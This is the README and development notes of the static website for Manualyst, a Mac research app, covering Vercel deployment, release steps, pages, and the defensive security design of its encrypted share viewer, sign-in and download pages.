# manualyst.com

**Manualyst is a research app that answers questions from the papers, reports, recordings and other sources you import,
and cites the page number printed in the document.** Tap a page number and that page opens; Check sources looks up the
numbers and quotes of an answer on the pages they cite. It is a free download for Mac, and Claude is not
required: its answers run through a model you have in LM Studio or Ollama, or your own Claude plan or API key. Download it, read
the docs and see explainers it made at **[manualyst.com](https://manualyst.com)**.

This repository is the source of that website, not of the app: what it does, the download, a showcase and the
docs. The rest of this file is the site's development notes.

The public website for Manualyst (app repository issue #45) is a static Astro site deployed on Vercel. The app
itself never runs here: the site hosts no library, chats, profiles or keys and proxies to nobody's server.

## Where it lives, and why

Its own repository (this folder), not a `site/` folder in the app repository, because:

- the app repository is private until its public release from a fresh history (#12), and a website
  repository can be shared with Vercel and collaborators without giving access to the app's source;
- the app keeps zero npm dependencies; the site has three (Astro and two font packages);
- the Vercel build never sees the app's code. The one file taken from it, `docs/install-macos.md`, is
  copied in by hand (below) and committed.

It is on GitHub as the public `kensteele/manualyst-site`, with CI (see [Testing](#testing)); Vercel deploys from its
CLI, not from the repository.

## Run, preview, deploy

Node 22.13 or later.

```bash
npm install
npm run dev        # http://127.0.0.1:8830, live reload
npm run build      # dist/, then scripts/check-content.mjs over it (fails the build, see below)
npm run preview    # serves dist/ on http://127.0.0.1:8830
```

Vercel deploys it from a checkout linked to the Vercel project (`vercel link`; the team and project
names are kept out of this public file). Deploy only from that linked checkout: a fresh worktree or clone
is not linked, and a deploy from it creates a new, stray project. Always pass the folder explicitly, so a
command run from anywhere else can never link or upload another folder:

```bash
vercel deploy --cwd /path/to/manualyst-site --scope <team> --environment preview   # a preview
vercel deploy --cwd /path/to/manualyst-site --scope <team> --prod                  # production: only with the owner's OK
```

Deploy a preview for review with `vercel deploy --cwd /path/to/manualyst-site --scope <team>` (no
`--prod`); production only after the owner approves.

Preview deployments are protected by Vercel Authentication: the owner sees them while logged in to
Vercel; anyone else gets the Vercel login. The custom domains are not protected.

Before a production deploy, `npm run check:deploy` must pass: it fails while a release text still has a placeholder
in place of a number (`npm test` does not, so that the texts can be reviewed before the numbers are measured).

After a production deploy, `node scripts/indexnow.mjs --since <the commit deployed before> --send` tells
IndexNow which pages changed (without `--send` it prints what it would send). Its key is the one
`public/<key>.txt` whose content is its own name; never run it for a preview.

The framework preset is Astro; build command `npm run build`, output `dist`. No functions, no
middleware, no storage. `.vercel/` (the link) is git-ignored.

### Domains and DNS

`manualyst.com` and `www.manualyst.com` are added to the project (www redirects to the apex with a
308). Set the records Vercel lists for them (`vercel domains inspect`) in Cloudflare as **DNS only (grey
cloud)**, not proxied, so Vercel can issue the certificates; see [DNS](#dns) below. A subdomain that the
owner's tunnel uses (#21) must never point at Vercel.

## Settings (build-time switches)

Both are off by default: with neither set, `/download/mac` says that the build offers no download and
no GitHub link appears anywhere. They are read at build time, so set them in Vercel
(Project, Settings, Environment Variables, for Preview and Production) and redeploy. `.env.example`
lists them. **Production has to be built with `PUBLIC_DOWNLOADS=open`**, as the build every test reads is.

| Variable | Effect |
| --- | --- |
| `PUBLIC_DOWNLOADS` | Set to `open`: `/download/mac` hands out the app through the service, with no account ("The download page", below) |
| `PUBLIC_GITHUB_REPO` | Set to `owner/name`: GitHub icon in the header, GitHub in the footer, source, install and issues links in the developer section. A value that is not `owner/name` is treated as unset (with a warning in the build log) |

Any other value of `PUBLIC_DOWNLOADS` never half-switches the page: a production build
(`VERCEL_ENV=production`) stops on it, since there a typo would quietly take the download off the live site;
any other build warns and treats it as unset. `signin`, the value from 0.1.11 on, is such a value now. With the
switch on, the footer's Releases link of `PUBLIC_GITHUB_REPO` is left out (no release is on GitHub).

**`PUBLIC_RELEASE_REPO` is gone.** Up to 0.1.10 it named a public GitHub repository, and `/download/mac`
read that repository's newest release in the browser and started the `.dmg` for this Mac's chip. Those
releases were deleted after 0.1.11, and with them went the page, its script, `src/lib/pick-dmg.js`, the
script's hash and `https://api.github.com` in the page's policy, and the half of the release check that read
GitHub. No file reads the variable any more: remove it from the Vercel project when convenient; while it is
still set, it changes nothing (`test/static/download.test.mjs` builds with it). Windows
(`/download/windows`) stays "coming later" until that build exists; it is a plain page to edit then. The
install steps under the download are `src/components/FirstOpen.astro` (signed and notarized from 0.1.1, with
one line for anyone still on 0.1.0).

### Releasing a new version

The rest of the site names the released version from one constant: `APP_VERSION` (and `APP_RELEASED`) in
`src/config.ts`. The home page, the blog's closing card, the docs (written as `%APP_VERSION%` in their Markdown,
replaced by `Doc.astro`), What's new's lede, `llms.txt` and the JSON-LD read it. For a release: change those two
lines, add an entry at the top of `releases` in `src/pages/whats-new.astro` from the app's `desktop/release-notes/`
(three to five short bullets; the release's post, linked by itself once it is built, has the rest),
give the release before it the date it came out (`date`), and re-sync the install doc if it changed. A `releases`
entry may be written before its release: What's new shows a release only once `APP_VERSION` has reached it, and the
current one is dated `APP_RELEASED`, so the two-line bump turns it on. `test/static/version.test.mjs` checks both
sides: the prepared release is not in the build, and a copy built with only the bump passes the version, link,
metadata, JSON-LD and sitemap checks and opens What's new with it (the release before keeping its own date). The
build fails when a release that is no longer the current one has no date. The post of the current release says
`pubDate: release`, and its calendar row `release`: both mean `APP_RELEASED`, so a release that moves by a day is one line.
With the next release, write the date into both (`test/static/calendar.test.mjs` fails until then). An entry's points are plain
text; what needs markup is a component of its own above them (`steps: true` on 0.1.17, `src/components/DoclingSteps.astro`).
`test/static/version.test.mjs` fails a build that shows any other version, except
history (What's new, "from 0.1.1", "Still on 0.1.0?"), or that says "Open Anyway", "unsigned", "not (yet) signed"
or "no automatic updates" outside a paragraph about 0.1.0 (the synced install doc is the app's own text and keeps
its section for 0.1.0). From 0.1.2, when the app installs updates itself after asking, it also fails on 0.1.1's update
wording ("tells you when a new version is out", "never installs", "a new version is a new download") outside What's
new and text about 0.1.1, and What's new's first entry must be dated `APP_RELEASED` and name `APP_VERSION` (its date
reads the constant). It is not read from anywhere at build time: the tests never reach the network, and the
download page's two links always lead to the service's newest release.

**From 0.1.11 a release is not on GitHub.** Its files go to Manualyst's own service (the Worker's README,
releases) and are handed out with no account, on `/download/mac` and, from 0.1.16, in the app; a copy at 0.1.11 to 0.1.15
gets them in the app once it is signed in. So a release post
links `/download/mac`, never a GitHub release page, and its ledger has no release record to cite. There
was no bridge release (the owner's decision): a copy at 0.1.10 or earlier still asks GitHub, is never
offered a newer release in the app, and is replaced by one download from the site. The home page's FAQ,
the download page (`data-dl-older`), the install doc, How it works, Privacy, What's new and `llms.txt` say
so, and `test/static/updates.test.mjs` pins each sentence; keep them while such copies may exist.

### Switching on GitHub links

When the repository is public (#12), set `PUBLIC_GITHUB_REPO=owner/name` and redeploy. The install
link points at the README's `#quick-start` heading. The public repository needs a name other than
the app's current one: with `PUBLIC_GITHUB_REPO=kensteele/bronco` the content check fails the build
(the first project's name must not appear on the site), by design.
The setting also puts a 44 px GitHub icon in the top bar, and since Compare is there it does not fit at 1024 px
(the Status row "Compare in the top bar, to an index"): make room in the bar first.

## Pages

`/` (landing), `/how-it-works`, `/showcase`, `/compare` (the index of every comparison, in the top nav and the
footer; its list is `src/lib/compare-index.ts`), `/compare/notebooklm` (Manualyst vs Gemini Notebook, sourced; linked
from the index, the footer, the home page's FAQ and How it works, not the top nav; the comparison post folded into it,
`/blog/manualyst-vs-gemini-notebook`, redirects there with a 308 from `vercel.json`'s `redirects`),
`/blog` with posts, tag pages and `/rss.xml`, `/whats-new` (a dated development log from the README's Status
table; each release is three to five bullets and a link to its post), `/docs` with fifteen pages in two groups (the app; from the source), `/download/mac`, `/download/windows` (hidden from search until Windows launches: `noindex`, out of the sitemap and the llms files, not linked from the nav, the footer or the home page; the Mac download page's "Looking for Windows?" still reaches it, and robots.txt does not disallow it), `/privacy` (marked as a draft, not legal
text), a 404 page, `/sitemap.xml`, `/robots.txt`, `/llms.txt` (linked from the footer), `/llms-full.txt` (the docs and the
comparison as one Markdown file) and `/<key>.txt`, the IndexNow key (`scripts/indexnow.mjs`). The header has a light and dark toggle
(stored in the browser as `manualyst-theme`; without it the system setting decides) and a menu
button below 64em (Escape closes it).

**The header's account link.** Every page with the site's layout has a link to `/signin` at the right of the
bar (from 64em; below that it is a row of the phone menu, under the pages). As built, and without JavaScript,
it reads "Sign in". The layout's script turns it into "Account" when this tab holds a session: it looks only
whether `public/share/session.js` has kept one under `manualyst-session` in `sessionStorage` (the same shape
check), asks the service nothing, and never puts anything of the session in the page. It says "Account" and
not the address because the session holds tokens, not the address, and reading it would take a request. The
session is the tab's alone, so a second tab reads "Sign in" until someone signs in there. The link's box is as
wide as the longer word, so the swap moves nothing, and between 64em and 76em the bar's gaps are drawn in so
the row still fits at 1024 px (`test/browser/header.test.mjs`: the same boxes signed out
and signed in, and no layout shift). The three pages of the sharing service have no site header and no link.

**Support.** `support@manualyst.com` (`SITE.support` in `src/config.ts`) is a Support link in the footer of
every page with the site's layout, one sentence on Privacy ("Questions and requests") and one line on
`/signin` for someone who cannot sign in. It is the only email address `scripts/check-content.mjs` lets a
build carry (`test/static/support.test.mjs`).

Three more pages belong to private links (next section): `/s/<id>` (the viewer), `/report` and `/signin`. They
are `noindex`, left out of the sitemap, and use `src/layouts/Bare.astro` instead of the site's layout. So does
`/admin`, the owner's page ("Page visits and the owner's stats", below), which nothing on the site links to.

## Private links: the viewer, Report and sign-in

The web half of the app's Share link (app issues #190 and #191; the contract is the approved comment on #190,
and `test/fixtures/share-contract-v1.json` is its shared fixture, byte-identical in the app and the Worker,
its sha256 pinned in `test/static/share.test.mjs`). The service these pages talk to is the Worker at
`https://api.manualyst.com` (`workers/api/`, its own README); the host is one constant, `API_BASE` in
`public/share/api.js`, and nothing in a page's address, storage or markup can change it.

| Part | Status | What it is |
| --- | --- | --- |
| `/s/<id>#k=<key>` | Built, tested in Chrome, Firefox and WebKit against a stand-in; live checks below | `src/pages/s.astro` and `public/share/viewer.js`. One static page; `vercel.json` rewrites every `/s/<id>` to it. It reads the encrypted page from the service once, opens it in the browser with the key from the fragment (AES-256-GCM, then gunzip), and puts it in a frame through `srcdoc`. The key is never sent to any server, put in web storage or a cookie, or logged; it is moved out of the address into the tab's history entry (below). States: loading, the page under a banner (with the expiry, a Report link and a button that closes the banner for this view; nothing is kept, so a reload shows it again), one view, gone, incomplete, newer, too old a browser, and an error line when the service gives no answer. |
| The frame | Same | `sandbox="allow-scripts allow-forms allow-modals allow-popups allow-downloads"`, the app's own five tokens, in the markup and never set from script. Never `allow-same-origin`, `allow-top-navigation*` or `allow-popups-to-escape-sandbox`. The viewer's own document only ever gets text it wrote itself. |
| Headers for `/s` and `/s/(.*)` | Same | The contract's Content-Security-Policy word for word, `Referrer-Policy: no-referrer`, `X-Robots-Tag`, `nosniff`, `Cross-Origin-Opener-Policy: same-origin`. The frame inherits the policy, so it is also the shared page's. |
| `/report#<id>` | Built, tested in Chrome against a stand-in | `src/pages/report.astro`, `public/share/report.js`: a reason, optional details (500 characters) and a Turnstile token, posted to `/v1/reports`. The id stays in the fragment. |
| `/signin` | Built, tested in Chrome against a stand-in | `src/components/SignIn.astro` and `public/share/signin.js`, `session.js`: the email, the emailed 6-digit code, then the account's state (waiting for approval, approved, paused, banned), Sign out and Delete my account. The session is `{accessToken, refreshToken, expiresAt}` in the tab's `sessionStorage`; the viewer never reads it. The download page of #192 reuses the component (`auto={false}`, then `mountSignIn(root, { onAccount })`). |
| Headers for `/report` and `/signin` | Same | A policy of their own: this site's scripts and Turnstile's, Turnstile's frame, the service, and no inline script. `Referrer-Policy: strict-origin`, not `no-referrer`: Turnstile's documentation does not say its frame works without knowing the embedding site, and the origin alone gives nothing away (a fragment is never in a referrer). Whether `no-referrer` would also work is a live check. |
| Turnstile | The live widget's key | `TURNSTILE_SITEKEY` in `public/share/turnstile.js` is the public site key of the widget for manualyst.com and www.manualyst.com; the secret that checks its tokens is the Worker's. Each form renders its own widget with an action (`signin`, `report`) and resets it after every request. |
| `/privacy` | Written | The section "Private links and sign-in" says what the service keeps, and that Resend sends the code emails and the account notices. |
| `/email/logo.png` | Added; the site is deployed with it first, and only then is the email template pushed (the push refuses until this address serves an image) | The mark as a 96 x 96 PNG on white, shown at 48 x 48 in the sign-in code email and the account notices (`workers/api/emails/`; that folder's README section "Emails" says how it is made). An email names it by its full address, so it stays at this path. |

**Why the pages are built this way.** `public/share/*.js` are plain modules served as they are, not Astro
scripts: Astro inlines a small script, and the policy of `/report` and `/signin` allows no inline script. The
same files are imported by the node tests. The bare layout loads no web font (the viewer's policy has no font
source of this site's) and no script of the site's.

**`vercel.json`.** The contract names `/s/(.*)`, which does not match `/s` itself (where the gone page is), so
`/s` has an entry of its own with the same headers. The site-wide `Referrer-Policy` moved to a source that
leaves these pages out: no path gets one header from two entries with different values, so nothing depends on
which entry Vercel lets win (`share.test.mjs` pins that). The forms' entry names `/report/index.html` and
`/signin/index.html` too, the built files' own paths, so the pages have their policy however they are asked
for (`/s/index.html` is under `/s/(.*)` already).

**A test key cannot go live unnoticed.** `scripts/check-content.mjs`, which every build runs, fails a
production build on Vercel itself (`VERCEL=1` and `VERCEL_ENV=production`) when `dist/share/turnstile.js`
carries one of Cloudflare's test site keys, or is missing. Local builds, CI and Vercel previews are not
stopped. The file carries the real key, so a production deploy passes; the test keys appear only in the
guard's own test.

**Delete my account** is on `/signin`, as the privacy page says: a second question that names what goes (the
sign-in and every shared page), then `DELETE /v1/account` with `X-Confirm: delete`, then the signed-out state.
A delete the service does not make leaves the account and the sign-in as they were and can be tried again,
but not always the shares: the Worker revokes every share before it deletes the sign-in, so the page says "The
account was not deleted, but its shared pages may already be gone. Try again." When the session turns out to
be over, the page says only that the tab is signed out and to sign in again if the account still exists: a
delete whose answer was lost looks the same from here. Sign out and delete both refresh a token that is over
or nearly over first, and sign out retries once after a refresh when the service refuses the token early.

**What the browsers do** (measured by `test/browser/share.test.mjs` in the installed Chrome and Playwright's
Firefox and WebKit builds):

- The `srcdoc` frame inherits the viewer's policy in all three: a script, an image and a request to a host
  outside it are refused with a `securitypolicyviolation`, and never become a request. The page's own inline
  scripts and styles, `eval`, a library from `cdn.jsdelivr.net`, `blob:` workers and downloads work.
- `frame-src` needs no entry: a `srcdoc` frame loads without one. It falls back to `child-src blob:`, which
  refuses every navigation of the frame itself, to another site or to a page of this one. Firefox and WebKit
  keep the shared page on screen; Chrome replaces it with its error page. Left alone, a plain link in a
  shared page would therefore blank it in Chrome and do nothing elsewhere, and an in-page link (`#notes`)
  would do the same, because the frame's base URL is the viewer's address (the kit's contents list handles
  its own clicks and was never affected). So the viewer
  puts a short prelude in front of every shared page (`PRELUDE` in `public/share/view.js`, pinned by a test):
  `<base target="_blank">`, which opens links and forms in a new tab and passes `base-uri 'none'` in all three
  engines because it has no `href`, and one small script for the two kinds of link a new tab is wrong for. An
  in-page link sets the frame's own `location.hash` (the frame stays at `about:srcdoc#notes`, scrolls, fires
  `hashchange` and matches `:target`, as in a tab of its own). A `javascript:` link, as menus are often
  written, gets `target="_self"`, so its click handlers run and no tab opens; the `javascript:` address
  itself runs only in WebKit, as it did before the base (Chrome and Firefox never ran one in this frame). It goes
  after the page's doctype, so the page keeps its rendering mode. A page that sets `location` from its own
  script is still refused, and in Chrome that still blanks it.
- Inside the frame the origin is `null`; `document.domain`, `localStorage`, `sessionStorage` and `indexedDB`
  throw. `document.cookie` throws in Chrome and Firefox; WebKit answers an empty string and drops the write.
- The frame can still open a popup to any address (`allow-popups`, as in the app; a test opens one). The
  policy's `connect-src` is therefore not the only way out of a shared page; the banner and Report are the
  answer to a page that misuses it.
- **The shared page cannot read the link's key.** A `srcdoc` frame's base URL is its parent's address, and
  Firefox reads it live, so a key left in the address (or put back after the frame loads) could be read from
  `document.baseURI` and sent away through a popup. The viewer therefore takes the key out of the address
  before anything else runs and keeps it in the tab's history entry (`history.state`), which the frame, having
  another origin, cannot reach. A reload still opens the page. The address bar then shows the link without
  its key, and the banner says so: "To pass this page on, send the original link: this tab's address no
  longer holds the key." Pasting the whole link into the same tab again changes only the fragment, so the
  viewer listens for `hashchange` and takes `k` out again at once (other fragment parameters stay; a
  different key reloads the tab). In Firefox, which reads the address live, a shared page that polls
  `document.baseURI` may still win the gap between the paste and that event.
- **A one-view link is not spent without a view** in three cases: a browser without `DecompressionStream` or
  WebCrypto is told it is too old before anything is read; a prerendered page and a tab that is not visible
  wait until they are shown. What still spends one: anything that runs the page's JavaScript in a visible
  browser and never shows a person the result, such as a mail or chat security scanner that opens links in a
  real browser.
- A request from the frame to the service carries `Origin: null`, which the Worker refuses.
- In Chrome under Playwright only: a sandboxed frame runs in a process of its own, and the first script the
  parser asks for there is dropped when requests are answered by the test. The CDN page therefore runs as
  written in Firefox, WebKit and a Chrome with `IsolateSandboxedIframes` off, and Chrome with its defaults
  loads the same library added after load. A real cross-origin script loads in Chrome without this.

**Live checks, once the Worker and the site are deployed** (none can run before):

- a real share from the app opened in another browser and on a phone; revoked in the app; then the same link
  says it is gone;
- `curl -sI https://manualyst.com/s/<id>` and `/s`, `/report`, `/signin`: the headers above, each once, with
  `Referrer-Policy: no-referrer` on the viewer and `strict-origin` on the two forms (the tests model Vercel;
  this is Vercel itself);
- a one-view link pasted into an app that draws link previews (Messages, Slack): the preview fetches only the
  page, never the share, so the view is not spent;
- the viewer's read passes the Worker's CORS and `Sec-Fetch-Site` rules from manualyst.com, and the same read
  from inside a shared page is refused (neither can be shown locally: the tests' answers skip the browser's
  CORS check, and 127.0.0.1 is another site);
- `https://manualyst.com/s/<id>` answers 200 with the viewer (the rewrite), `/s/` redirects to `/s`;
- a shared page that loads a library from a CDN, opened in Chrome as written;
- the Report form and sign-in with the site's real Turnstile key, and a report arriving in the admin script;
- Delete my account on `/signin` with a real account that has a live share: the share's link says it is gone,
  and signing in again makes a new, empty account;
- a one-view link opened twice; and a one-view link opened in a background tab, which is spent only when the
  tab is looked at;
- in Safari and Firefox on a real device: after the page opens, the address bar shows no `#k=`, a reload
  opens the page again, and a link inside the page opens a new tab.

## The download page

`/download/mac` hands out the app through the service (`api.manualyst.com`, `workers/api`), since no release file
is on GitHub (app issue #192). From 0.1.11 it asked for a signed-in account first; that page is gone, and a
download needs no account. The shapes of the routes it uses are in `test/fixtures/download-contract-v2.json`. The
service's signed-in routes stay for the app's own updates up to 0.1.15; theirs are in `download-contract-v1.json`
beside it. Both files are byte-identical in the app and the Worker; `test/static/download.test.mjs` pins each one's sha256.

| Part | Status | What it is |
| --- | --- | --- |
| The switch | Built and tested; **live since 2026-12-16**: the tests' build has it (`prodEnv` in `test/lib/build.mjs`), and the coordinator sets `PUBLIC_DOWNLOADS=open` for Production and Preview in Vercel at the deploy, now that the service's public routes are live (2026-12-16) | `src/config.ts`, `DOWNLOADS_OPEN`. `open` builds the page below. Without it the page offers no download and says so (`data-downloads="off"`). A production build stops on any other value, `signin` included. |
| `/download/mac` with the switch | Built, and tested in Chrome, Firefox and WebKit with JavaScript on and off against a stand-in; live since 2026-12-16. Live checks after the deploy: the page answers 200 with its two links, each gives a file whose sha256 is the manifest's, also with JavaScript off and on a phone; the page shows the newest version and its checksums (the read passes the service's CORS rule, which the tests only imitate); and on a real phone the button opens the share sheet | `src/components/DownloadOpen.astro` and `public/share/download.css`. Two plain links, `https://api.manualyst.com/v1/public/download/arm64` and `.../x64`, with no form, no Turnstile and no need of a script; the facts line, the requirements, what a copy already installed does (from 0.1.16 it updates with no account, at 0.1.11 to 0.1.15 through one, and at 0.1.10 or earlier it finds no newer version), and "Which Mac do I have?". **What `public/share/download.js` adds:** on a Mac, this Mac's chip first (Apple silicon where the browser does not say); on a phone, an iPad or any other computer, the sentence "Manualyst is a Mac app...", one button that sends the page's address to the Mac (the share sheet, else Copy the link, else no button) and the two links in the closed part "Download it here anyway"; and from one read of `/v1/public/releases/latest`, with no token, the newest version, its date, and in the closed checksums each file's size and sha256. When that read fails in any way (an error, an HTML page of Cloudflare's, no answer, a release without one chip's file) the page stays as it was built and shows no error. The script is render-blocking where a browser knows that, so a phone's layout is there at the first paint. A release's optional `minMacos` is not read: the service does not send it, and the requirement on the page is the site's own text. |
| Headers for `/download/mac` | Same; applies to the page of every build | One entry in `vercel.json`: a policy with this site's scripts, the service, no frame, and inline scripts **by sha256 hash only** (the layout has three: the theme, the menu and account link, the reveal on scroll). `test/static/download.test.mjs` recomputes the hashes from both builds and fails on a missing or an unused one, and prints the list to put in `vercel.json`: after any change to an inline script of `Base.astro` this entry changes with it. **The build enforces it too**: `scripts/check-content.mjs`, which every `npm run build` runs (Vercel's included), hashes the inline scripts of the `/download/mac` page it just built and fails the build when a hash, or the host of a script from elsewhere, is missing from this entry's `script-src`, printing what to add; a page with no policy beside it fails as well. So a new script of the layout cannot ship before the policy knows it. What a script then asks for (`connect-src`) cannot be read from the markup and stays a matter for the browser tests, with one exception: the analytics loader (`/analytics.js`, #203) is a file of the site's own, so the markup shows only `'self'`, and the build reads from the loader the host of the script it adds and the address that script reports to, and fails when the policy lacks either. Both are in the entry: `https://static.cloudflareinsights.com` in `script-src`, `https://cloudflareinsights.com` in `connect-src`. The entry carries the layout's three hashes and nothing of the page's own: the sign-in page's fourth, Turnstile's host and its `frame-src` went with that page. `Referrer-Policy: strict-origin`: another host is told the origin alone. No `X-Robots-Tag`: the page stays indexed and in the sitemap. |
| `npm run check:release` | Built, and tested on stand-ins; not run against the live service yet | `scripts/check-release.mjs` checks, from outside, that the release is open to anyone and the rest is shut: the live page answers 200, hands out downloads without an account (`data-downloads="open"`, with the address of each chip's download) and names no GitHub release address; `/v1/public/releases/latest` is 200 with a version and its four files; `/v1/public/download/arm64` is a 302 to a signed link of the contract's pattern, which is not printed; the file behind that link is there (`HEAD`: 200 with a size); a `/v1/dl/` address without a signature, and one with a made-up signature of either kind of link, is `403 forbidden`; and `/v1/releases/latest` without a token is still `401 unauthorized`. It sends no token, asks GitHub nothing and reads no file; the link it has made is asked with `HEAD` alone, which sends no bytes and counts as no download. An address that does not answer within 30 seconds fails its own check. One thing only the live run shows: that the answer to the `HEAD` still has its `Content-Length` after Cloudflare. A live page that is not the open page fails it, so **its push waits until that page is live**: a push of any branch that changes the script or its workflow runs it. The half that read a public GitHub release (up to 0.1.10) is gone, with its fixture and `src/lib/pick-dmg.js`. |
| Privacy | Written, the same in every build; live since 2026-12-16, with the open page | That the download page needs no account and what its one read of the newest release carries; what a download keeps (the version, the file, the time, which client, the link's random value and its expiry; no account, no address and no hash of one), and the keyed hash of the address that the limit on making links keeps for about two hours; what a download as an account keeps (an update of a copy at 0.1.11 to 0.1.15, and those made here while the page asked for a sign-in: the same rows), and that an update from 0.1.16 is counted and limited as a download from the page is. `test/static/privacy.test.mjs` holds these to every column of the Worker's two tables and to its constants, so a new column fails it. No sentence may say that a count can never be joined to an address: the hash of the limit exists beside it for a while. The other limits, and the kept address of a banned or paused account that was deleted, are plain hashes, so Privacy says only "a hash" of them. What the service's log has, with the address Cloudflare adds to each line and the seven days it keeps them (Cloudflare's docs, read 2026-12-16; a change there changes the page). That asking for a sign-in code is enough for Supabase to keep the address. Also: the app asks the service for updates, from 0.1.16 with no account and nothing kept, at 0.1.11 to 0.1.15 as the account (older copies ask GitHub); that the limits count the update checks of 0.1.11 to 0.1.15 by account and download links by address; what naming speakers sends to Claude; that from 0.1.16 only sharing needs an account; and where the Mac app keeps its sign-in (the macOS keychain, else a file only your macOS account can read). |
| The site's text for 0.1.11 | Superseded by the row for 0.1.16, but for what it says of a copy at 0.1.10 or earlier; was written and pinned (`test/static/updates.test.mjs`, `claims.test.mjs`) | Updates and the download need a free Manualyst account (an email address and its 6-digit code; a download needs no approval), everything else in the app works without one, and a copy at 0.1.10 or earlier is replaced by one download: the home page (under the download button, two answers), `/download/mac` (`data-dl-older`), the install doc's Updates section, How it works, What's new (the entry and the lede), `llms.txt`, the docs index and the release post. No page outside the blog says the current app asks GitHub. |
| The site's text for 0.1.12 | Written and pinned (`test/static/updates.test.mjs`, `review-copy.test.mjs`) | What's new and the release post name the labeled recording's graph (app #209), macOS 13 as the minimum and the two plugins of Claude Code (app #210). Every page that says what works without an account now leaves out Share link, which needs one. The Legal page names the runs that start by themselves for a small document and the two switches that stop them. |
| The site's text for 0.1.13 | Written and pinned (`test/static/updates.test.mjs`, `review-copy.test.mjs`) | What's new and the release post name Share link without the Publish setting (app #217), a video's comments in the document graph (app #215) and whole speaker names with the project page's note (app #216). Share link, `llms.txt` and the comparison no longer say sharing needs the Publish setting; Recordings and Document graphs say what 0.1.13 changed. |
| The site's text for 0.1.14 | Written and pinned (`test/static/updates.test.mjs`, `aiseo.test.mjs`); on branch `release-0.1.14`, not deployed; written before the release was built | What's new and the release post name the site crawl (a bare address crawls, 25 pages unless more are chosen; an address with a path is one page; each page cited with its address; Crawl again), the chat's proposal of more pages (Add these pages), the Website kind, the site's logo as the project's picture, System, Light or Dark, the new look of interactive pages and Copy link saying Copied. The docs index has a website project among its words, Interactive pages says the look is in 0.1.14, and `llms.txt` has a line for websites. There is no docs page for websites yet. |
| The site's text for 0.1.15 | Written and pinned (`test/static/updates.test.mjs`, `claims.test.mjs`, `review-copy.test.mjs`) | What's new and the release post name code repositories, folder and zip import, the app's phone link, website graphs, Send feedback and the top bar's buttons. Phone access is an app page now (the phone button first, the tunnel and guest links from the source after it), and Privacy says what passes through Cloudflare and what is downloaded from GitHub. The docs and guides that sent a reader to the project menu for New project, Settings and the Map name the top bar. |
| The site's text for 0.1.16 | Written and pinned (`test/static/updates.test.mjs`, `claims.test.mjs`, `requirements.test.mjs`, `privacy.test.mjs`, `review-copy.test.mjs`); live since 2026-12-16; written from the app at cc6d5ae and read again at the release commit 2329c15 (between the two only its docs, its release note and its version changed). It goes live only after the release does | **No account for downloads and updates.** Two sentences in `src/config.ts` (`ACCOUNT`, `FREE_DOWNLOAD`) stand word for word wherever the site says it; every page that speaks of updates says that a copy at 0.1.11 to 0.1.15 still needs the account, and what one at 0.1.10 or earlier does. **Guest links** (app #261) are removed everywhere but the dated records (What's new's log, old posts and their ledgers); the phone page has "Guest links are gone". **The phone page** says the link is shown once its address answers, gives no number for Cloudflare's delay, and says that the source's own tunnel prints its link at once. The command line page says what `manualyst doctor` leaves out and what `--names` adds. Three lines that still called the phone link source-only (the home page's answer, the comparison's Sharing row, the documentation chatbot page) say it is in the app from 0.1.15. What's new's entry links its post once there is one. |
| Claude is not required (2026-12-26) | Written and pinned (`test/static/claude-optional.test.mjs`, with pins updated in `semrush-content`, `aiseo-content`, `privacy` and `updates`); not deployed. What only Claude Code does was read against the app's code for 0.1.19 on 2026-12-26 (`content/sources/claude-plan.md`) | The owner's word: no page may claim or suggest that Claude is required, since a model in LM Studio or Ollama is enough to set the app up and to ask questions. **The requirement sentence** (`REQUIREMENTS`) now says that first and Claude as a choice after it; the row for 0.1.18 below had it the other way round. Every page's text was read for it. The test reads each paragraph, table cell, description, structured answer and text file of the build, and fails when one names a Claude plan, Claude Code or a key as what the app needs with no local choice beside it; its few exceptions stand in the test, each with its reason. What only Claude does (figure descriptions, translation, speakers' names, document graphs, interactive pages) is called an extra. **What Claude does by itself after an import** has its condition wherever the site tells it: it runs only if you use Claude Code, which from 0.1.19 is off with Never use it in Settings, so these pages go live only together with 0.1.19. The test's rules also hold text outside paragraphs and the page title, and a list of made-up sentences says which wordings they catch and which they miss. The two older posts that say every chat runs through Claude Code keep their words under a dated line. |
| The site's text for 0.1.19 | Written and pinned (`test/static/updates.test.mjs`) before the release was built, on branch `release-0.1.19`; not deployed. Read against the app at fd8ebf4, its later branches up to c5da8072 and the release note at 19d21caa. The numbers of the comparison with 0.1.18 are missing, and `npm run check:deploy` fails until they are there | What's new and the release post begin with who answers: Setup's question, the default, Claude Code set to Never use it, a key from the environment, and that an exported key is no longer passed on to Claude Code; `/docs/claude-plan#who-answers-by-default` has the whole of it, and `docs/install-mac.md` has the app's own text on it. They also name a crawl's progress, the choice to go on when robots.txt refuses, the advisor that is off until its box is ticked, the pages that could not be shared, and Crawl4AI, which the reader updates by hand. No page says any more that robots.txt is always followed: `/docs/limits`, `/use-cases/documentation-chatbot` and `llms.txt` name the exception. `/docs/share-link` says that the notice of a one-view link does not come back, since the page is gone by then. |
| The site's text for 0.1.18 | Written before the release, live with the deploy that follows it. Read against the app at 242c4f5, the frozen code, and its release note and README. The release's day is one line, `APP_RELEASED`: the post and its calendar row say `release`. One text waits for the check of the signed app, and `npm run check:deploy` fails until it is there | **Who answers:** Claude Code stays first in the requirement sentence, since the citations are measured with it on real documents; a model in LM Studio or Ollama is named beside it. `/guides/lm-studio-ollama-rag` has the steps, what is missing and six models measured, failures included. A page that says where a question goes says so for both ways, and the pages about privacy name LM Link (LM Studio may pass a question to a linked computer) and Ollama's own update check. No page promises that such answers stay on the Mac or work without a connection, and no model is called recommended: the table says what was measured, on easy made-up documents. |
